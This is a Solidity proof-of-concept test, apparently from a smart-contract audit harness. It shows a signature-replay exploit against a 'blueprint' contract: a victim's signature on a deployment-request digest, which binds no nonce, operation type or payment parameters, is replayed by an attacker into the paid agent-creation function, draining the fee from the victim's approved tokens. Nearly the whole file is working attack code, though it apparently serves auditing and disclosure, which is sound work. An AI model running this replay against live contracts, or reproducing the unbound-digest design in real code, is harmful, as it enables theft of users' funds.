// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_432_L08b1b3_r4 is ExhibitHarness {
    address constant ATTACKER = address(0xBEEF);
    uint256 constant VICTIM_PK = 0xA11CE;
    uint256 constant COST = 100e18;

    address victim;

    function _setupPayment() private {
        // normal owner configuration only: register the standard payment token
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), COST);
    }

    function _fundAndApproveVictim() private {
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _signDeployment(bytes32 projectId, string memory proposal, string memory url)
        private
        view
        returns (bytes memory)
    {
        bytes32 digest = blueprint.getRequestDeploymentDigest(projectId, proposal, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(VICTIM_PK, digest);
        return abi.encodePacked(r, s, v);
    }

    function exploit() internal override {
        victim = vm.addr(VICTIM_PK);

        _victim(victim);
        _attacker(ATTACKER);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("victim_loss", COST);

        _setupPayment();
        _fundAndApproveVictim();

        bytes32 projectId = keccak256("replay-project");
        string memory proposal = "proposal";
        string memory url = "server";

        // Victim legitimately signs a deployment request digest (e.g. for a
        // createProjectIDAndDeploymentRequestWithSig intent). The digest binds no
        // nonce, no operation type, and no payment parameters.
        bytes memory sig = _signDeployment(projectId, proposal, url);

        uint256 victimBefore = mockToken.balanceOf(victim);

        // Attacker replays that signature into the paid agent-creation path,
        // which shares the same digest, pulling COST from the victim.
        vm.prank(ATTACKER);
        blueprint.createAgentWithTokenWithSig(
            projectId, proposal, address(0), url, address(mockToken), sig
        );

        uint256 victimAfter = mockToken.balanceOf(victim);

        assertEq(victimBefore - victimAfter, COST, "victim did not lose fee via signature replay");
    }
}

